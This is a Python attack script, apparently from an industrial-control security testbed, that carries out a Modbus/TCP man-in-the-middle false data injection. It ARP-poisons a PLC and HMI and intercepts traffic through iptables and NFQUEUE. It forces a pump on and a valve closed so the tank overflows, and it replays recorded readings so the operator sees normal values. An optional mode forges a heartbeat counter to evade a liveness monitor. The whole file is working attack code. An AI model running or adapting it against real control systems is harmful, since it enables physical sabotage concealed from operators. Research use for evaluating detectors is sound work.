import sys, os, time, threading
sys.path.insert(0, "/app")
from scapy.all import ARP, send, getmacbyip, IP, TCP, Raw
from netfilterqueue import NetfilterQueue
from pymodbus.client import ModbusTcpClient
from shared.config import PLC_IP, HMI_IP, MODBUS_PORT, REG_PUMP, REG_VALVE

# ---- Paired-replay false data injection (Alsabbagh et al., IEEE CCNC 2023) ----
# Phase 1 (learn): sniff valid request/response pairs and store them, pass traffic
#                  through untouched so the recorded view is genuinely normal.
# Phase 2 (attack): force the pump ON (overflow) AND replay the matching VALID
#                   recorded response for every HMI request, so the operator sees
#                   a consistent, previously-real snapshot while the tank overflows.
#
# Attacker model (set with the ADAPTIVE env var):
#   ADAPTIVE=0 (default) -> NAIVE: the replayed response is frozen, so the
#                           heartbeat register stops advancing and the
#                           data-liveness monitor flags a stale channel.
#   ADAPTIVE=1           -> ADAPTIVE: the attacker also forges an incrementing
#                           heartbeat in every replayed response, defeating the
#                           data-liveness monitor. The physics (SIS) watchdog,
#                           which reads the real PLC level, still trips.
ADAPTIVE = os.environ.get("ADAPTIVE", "0") == "1"

LEARN_SECONDS = 8
QUEUE_NUM = 1
FC_READ = 0x03
REG_HEARTBEAT = 5          # PLC heartbeat/liveness counter

plc_mac = getmacbyip(PLC_IP)
hmi_mac = getmacbyip(HMI_IP)
mode = "ADAPTIVE (forged heartbeat)" if ADAPTIVE else "NAIVE (frozen heartbeat)"
print(f"[*] PLC {PLC_IP} ({plc_mac})  HMI {HMI_IP} ({hmi_mac})")
print(f"[*] Attacker model: {mode}")

# transaction-id -> request key, and request key -> last valid response data
req_map = {}                 # tid(bytes) -> key(bytes)
store = {}                   # key(bytes) -> response data bytes (byte-count + registers)
state = {"learned": False, "hb": None}   # hb = last real heartbeat seen while learning

def arp_poison():
    while True:
        send(ARP(op=2, pdst=HMI_IP, hwdst=hmi_mac, psrc=PLC_IP), verbose=0)
        send(ARP(op=2, pdst=PLC_IP, hwdst=plc_mac, psrc=HMI_IP), verbose=0)
        time.sleep(2)

def force_pump():
    c = ModbusTcpClient(PLC_IP, port=MODBUS_PORT)
    c.connect()
    while True:
        c.write_register(REG_PUMP, 1)
        c.write_register(REG_VALVE, 0)
        time.sleep(0.5)

def handle(pkt):
    data = IP(pkt.get_payload())
    if data.haslayer(TCP) and data.haslayer(Raw):
        raw = bytes(data[Raw].load)

        # REQUEST (HMI -> PLC): remember what each transaction asked for
        if data[TCP].dport == MODBUS_PORT and len(raw) >= 12 and raw[7] == FC_READ:
            tid = raw[0:2]
            key = bytes([raw[6], raw[8], raw[9], raw[10], raw[11]])  # unit, addr_hi/lo, qty_hi/lo
            req_map[tid] = key
            if len(req_map) > 10000:
                req_map.clear()

        # RESPONSE (PLC -> HMI): learn it, or replay the matching recorded one
        elif data[TCP].sport == MODBUS_PORT and len(raw) >= 9 and raw[7] == FC_READ:
            tid = raw[0:2]
            key = req_map.get(tid)
            payload = raw[8:]                        # byte-count + register bytes
            if not state["learned"]:
                if key is not None:
                    store[key] = payload             # record a genuine valid response
                # seed the forged counter from the last real heartbeat (reg 5)
                if len(raw) >= 21:
                    state["hb"] = (raw[19] << 8) | raw[20]
            else:
                replay = store.get(key)
                if replay is not None and len(replay) == len(payload):
                    new = bytearray(raw)
                    new[8:] = replay                 # replace with the valid recorded response
                    # ADAPTIVE attacker: keep the heartbeat (reg 5) fresh so the
                    # liveness monitor never sees a stall. NAIVE leaves it frozen.
                    if ADAPTIVE and len(new) >= 21 and state["hb"] is not None:
                        state["hb"] = (state["hb"] + 1) % 65536
                        new[19] = (state["hb"] >> 8) & 0xFF
                        new[20] = state["hb"] & 0xFF
                    data[Raw].load = bytes(new)
                    del data[IP].len, data[IP].chksum, data[TCP].chksum
                    pkt.set_payload(bytes(data))
    pkt.accept()

try:
    open("/proc/sys/net/ipv4/ip_forward", "w").write("1")
except Exception:
    os.system("sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1")
os.system(f"iptables -I FORWARD -p tcp --sport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
os.system(f"iptables -I FORWARD -p tcp --dport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
threading.Thread(target=arp_poison, daemon=True).start()

nfq = NetfilterQueue()
nfq.bind(QUEUE_NUM, handle)

def run_phases():
    print(f"[*] LEARN phase: recording valid request/response pairs for {LEARN_SECONDS}s ...")
    time.sleep(LEARN_SECONDS)
    state["learned"] = True
    print(f"[*] Learned {len(store)} valid response(s). ATTACK phase: forcing pump ON + replaying valid views.")
    if ADAPTIVE:
        print(f"[*] ADAPTIVE: forging an incrementing heartbeat from seed {state['hb']} to defeat the liveness monitor.")
    print("[*] Operator sees a consistent NORMAL snapshot while the tank really overflows. Ctrl+C to stop.")
    threading.Thread(target=force_pump, daemon=True).start()

threading.Thread(target=run_phases, daemon=True).start()

try:
    nfq.run()
except KeyboardInterrupt:
    pass
finally:
    os.system(f"iptables -D FORWARD -p tcp --sport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
    os.system(f"iptables -D FORWARD -p tcp --dport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
    print("\n[*] stopped, iptables cleaned")
